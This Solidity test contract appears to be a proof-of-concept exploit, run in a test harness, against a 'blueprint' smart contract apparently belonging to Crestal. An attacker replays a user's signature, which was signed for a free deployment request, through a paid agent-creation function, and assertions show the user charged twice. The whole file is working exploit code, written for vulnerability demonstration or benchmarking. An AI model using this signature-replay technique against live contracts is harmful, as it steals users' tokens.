// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9017_L00b1_r3 is ExhibitHarness {
    uint256 constant ALICE_PK = 0xA11CE;
    uint256 constant BOB_PK = 0xB0B;
    uint256 constant COST = 100e18;
    string constant URL = "app.crestal.network";

    function exploit() internal override {
        address alice = vm.addr(ALICE_PK);
        address bob = vm.addr(BOB_PK);
        address attacker = address(0xBEEF);
        address token = address(mockToken);

        _setup(token, alice, bob);

        _victim(alice);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(token);
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);
        _impact("charged_amount", COST * 2);
        _impact("repeat_count", 2);

        uint256 aliceBefore = mockToken.balanceOf(alice);
        uint256 feeBefore = mockToken.balanceOf(blueprint.feeCollectionWalletAddress());

        // Third party bob uses the legitimate deployment-request path: no charge.
        bytes32 pidBob = bytes32(uint256(99));
        bytes memory bobSig = _sign(BOB_PK, pidBob, "bobProposal", URL);
        vm.prank(bob);
        blueprint.createProjectIDAndDeploymentRequestWithSig(pidBob, "bobProposal", URL, bobSig);
        assertEq(mockToken.balanceOf(bob), COST, "bob should not be charged");

        // Attack 1: Alice signed a deployment digest intending the free
        // createProjectIDAndDeploymentRequestWithSig path; attacker instead
        // submits it to createAgentWithTokenWithSig, which charges Alice.
        bytes32 pid1 = bytes32(uint256(1));
        bytes memory sig1 = _sign(ALICE_PK, pid1, "proposal1", URL);
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid1, "proposal1", address(0), URL, token, sig1);

        // Attack 2: repeat with a fresh projectId to show repeatability.
        bytes32 pid2 = bytes32(uint256(2));
        bytes memory sig2 = _sign(ALICE_PK, pid2, "proposal2", URL);
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid2, "proposal2", address(0), URL, token, sig2);

        uint256 aliceAfter = mockToken.balanceOf(alice);
        uint256 feeAfter = mockToken.balanceOf(blueprint.feeCollectionWalletAddress());

        assertEq(aliceBefore - aliceAfter, COST * 2, "Alice charged twice");
        assertEq(feeAfter - feeBefore, COST * 2, "Fee wallet received twice");
    }

    function _setup(address token, address alice, address bob) private {
        blueprint.addPaymentAddress(token);
        blueprint.setCreateAgentTokenCost(token, COST);
        mockToken.mint(alice, COST * 2);
        vm.prank(alice);
        mockToken.approve(address(blueprint), COST * 2);
        mockToken.mint(bob, COST);
        vm.prank(bob);
        mockToken.approve(address(blueprint), COST);
    }

    function _sign(uint256 pk, bytes32 pid, string memory prop, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}

